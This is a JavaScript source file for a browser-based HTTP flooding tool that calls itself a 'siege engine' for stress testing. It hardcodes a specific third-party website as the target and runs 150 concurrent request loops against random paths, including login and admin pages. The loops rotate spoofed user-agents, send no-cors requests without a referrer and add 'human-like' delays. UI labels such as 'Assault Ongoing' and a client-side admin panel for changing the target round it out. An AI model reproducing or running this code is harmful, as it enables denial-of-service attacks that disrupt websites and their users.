/**
 * DIPSIK SIEGE ENGINE v2.0
 * Browser-based Stress Testing Matrix
 */

// --- CONFIGURATION ---
const CONFIG = {
    targetHost: "https://cssoxfordgrammar.site",
    threadCount: 150,
    requestPerEngine: 500,
    paths: [
        "/", "/index.php", "/home", "/wp-login.php", "/admin",
        "/api/v1/users", "/contact", "/about", "/products",
        "/images/logo.png", "/css/style.css", "/js/main.js",
        "/search?q=test", "/category/products?page="
    ],
    userAgents: [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:85.0) Gecko/20100101 Firefox/85.0"
    ],
    admin: {
        user: "admin",
        pass: "password2026"
    }
};

// --- STATE ---
let state = {
    isRunning: false,
    strikes: 0,
    failures: 0,
    startTime: null,
    totalEngines: CONFIG.threadCount,
    timerInterval: null
};

// --- DOM ELEMENTS ---
const el = {
    strikes: document.getElementById('count-strikes'),
    failures: document.getElementById('count-failures'),
    engines: document.getElementById('count-engines'),
    displayUrl: document.getElementById('display-url'),
    elapsedTime: document.getElementById('elapsed-time'),
    btnStart: document.getElementById('btn-start'),
    btnStop: document.getElementById('btn-stop'),
    btnAdmin: document.getElementById('btn-admin'),
    btnApply: document.getElementById('btn-apply-config'),
    configPanel: document.getElementById('config-panel'),
    loginModal: document.getElementById('login-modal'),
    btnLogin: document.getElementById('btn-login-submit'),
    inputUser: document.getElementById('login-username'),
    inputPass: document.getElementById('login-password'),
    loginError: document.getElementById('login-error'),
    inputUrl: document.getElementById('input-url'),
    inputThreads: document.getElementById('input-engines'),
    engineStatus: document.getElementById('engine-status'),
    progStrikes: document.getElementById('progress-strikes'),
    progFailures: document.getElementById('progress-failures')
};

// --- SIEGE CORE ---

async function launchStrike() {
    if (!state.isRunning) return;

    try {
        const path = CONFIG.paths[Math.floor(Math.random() * CONFIG.paths.length)];
        const url = CONFIG.targetHost.endsWith('/')
            ? CONFIG.targetHost.slice(0, -1) + path
            : CONFIG.targetHost + path;

        const finalUrl = url.includes('page=') ? url + Math.floor(Math.random() * 100) : url;

        // Use no-cors to allow cross-origin requests without reading response
        await fetch(finalUrl, {
            mode: 'no-cors',
            cache: 'no-cache',
            referrerPolicy: 'no-referrer',
            headers: {
                'User-Agent': CONFIG.userAgents[Math.floor(Math.random() * CONFIG.userAgents.length)]
            }
        });

        state.strikes++;
    } catch (error) {
        state.failures++;
    }

    updateUI();

    // Continue if still running
    if (state.isRunning) {
        // Human-like delay (mimicking Python logic)
        setTimeout(launchStrike, Math.random() * 100 + 10);
    }
}

function startSiege() {
    if (state.isRunning) return;

    state.isRunning = true;
    state.startTime = Date.now();
    state.strikes = 0;
    state.failures = 0;

    el.btnStart.disabled = true;
    el.btnStop.disabled = false;
    el.btnStart.textContent = "Assault Ongoing...";
    el.engineStatus.style.backgroundColor = "#00f2ff";
    el.engineStatus.style.boxShadow = "0 0 10px #00f2ff";

    // Spawn engines
    for (let i = 0; i < CONFIG.threadCount; i++) {
        setTimeout(launchStrike, i * 50); // Staggered start
    }

    state.timerInterval = setInterval(updateTimer, 1000);
}

function stopSiege() {
    state.isRunning = false;
    clearInterval(state.timerInterval);

    el.btnStart.disabled = false;
    el.btnStop.disabled = true;
    el.btnStart.textContent = "Initiate Siege";
    el.engineStatus.style.backgroundColor = "#ff007a";
    el.engineStatus.style.boxShadow = "0 0 10px #ff007a";

    console.log("Siege Scuttled.");
}

// --- UI UPDATES ---

function updateUI() {
    el.strikes.textContent = state.strikes.toLocaleString();
    el.failures.textContent = state.failures.toLocaleString();
    el.engines.textContent = state.isRunning ? CONFIG.threadCount : 0;

    const total = state.strikes + state.failures || 1;
    el.progStrikes.style.width = (state.strikes / total * 100) + '%';
    el.progFailures.style.width = (state.failures / total * 100) + '%';
}

function updateTimer() {
    const elapsed = Date.now() - state.startTime;
    const h = Math.floor(elapsed / 3600000).toString().padStart(2, '0');
    const m = Math.floor((elapsed % 3600000) / 60000).toString().padStart(2, '0');
    const s = Math.floor((elapsed % 60000) / 1000).toString().padStart(2, '0');
    el.elapsedTime.textContent = `${h}:${m}:${s}`;
}

// --- ADMIN & CONTROLS ---

el.btnStart.addEventListener('click', startSiege);
el.btnStop.addEventListener('click', stopSiege);

el.btnAdmin.addEventListener('click', () => {
    el.loginModal.style.display = 'flex';
});

el.btnLogin.addEventListener('click', () => {
    const user = el.inputUser.value;
    const pass = el.inputPass.value;

    if (user === CONFIG.admin.user && pass === CONFIG.admin.pass) {
        el.loginModal.style.display = 'none';
        el.configPanel.style.display = 'block';
        el.btnAdmin.style.display = 'none';
    } else {
        el.loginError.style.display = 'block';
        setTimeout(() => el.loginError.style.display = 'none', 3000);
    }
});

el.btnApply.addEventListener('click', () => {
    const newUrl = el.inputUrl.value;
    const newThreads = parseInt(el.inputThreads.value);

    if (newUrl) {
        CONFIG.targetHost = newUrl;
        el.displayUrl.textContent = newUrl.replace('https://', '').replace('http://', '');
    }

    if (!isNaN(newThreads)) {
        CONFIG.threadCount = newThreads;
        el.engines.textContent = CONFIG.threadCount;
    }

    alert("Parameters Updated. Existing engines will continue until scuttled.");
});

// Closing modal on click outside
window.onclick = (event) => {
    if (event.target == el.loginModal) el.loginModal.style.display = "none";
};

// --- ANIMATION ENGINE (Background) ---

const canvas = document.getElementById('canvas-bg');
const ctx = canvas.getContext('2d');

let particles = [];
function resize() {
    canvas.width = window.innerWidth;
    canvas.height = window.innerHeight;
}

class Particle {
    constructor() {
        this.reset();
    }
    reset() {
        this.x = Math.random() * canvas.width;
        this.y = Math.random() * canvas.height;
        this.size = Math.random() * 2 + 1;
        this.speedX = Math.random() * 1 - 0.5;
        this.speedY = Math.random() * 1 - 0.5;
        this.color = Math.random() > 0.5 ? '#00f2ff' : '#7000ff';
        this.opacity = Math.random() * 0.5 + 0.1;
    }
    update() {
        this.x += this.speedX;
        this.y += this.speedY;

        if (this.x < 0 || this.x > canvas.width || this.y < 0 || this.y > canvas.height) {
            this.reset();
        }
    }
    draw() {
        ctx.beginPath();
        ctx.arc(this.x, this.y, this.size, 0, Math.PI * 2);
        ctx.fillStyle = this.color;
        ctx.globalAlpha = this.opacity;
        ctx.fill();
    }
}

function initParticles() {
    particles = [];
    for (let i = 0; i < 100; i++) {
        particles.push(new Particle());
    }
}

function animate() {
    ctx.clearRect(0, 0, canvas.width, canvas.height);
    particles.forEach(p => {
        p.update();
        p.draw();
    });
    requestAnimationFrame(animate);
}

window.addEventListener('resize', resize);
resize();
initParticles();
animate();
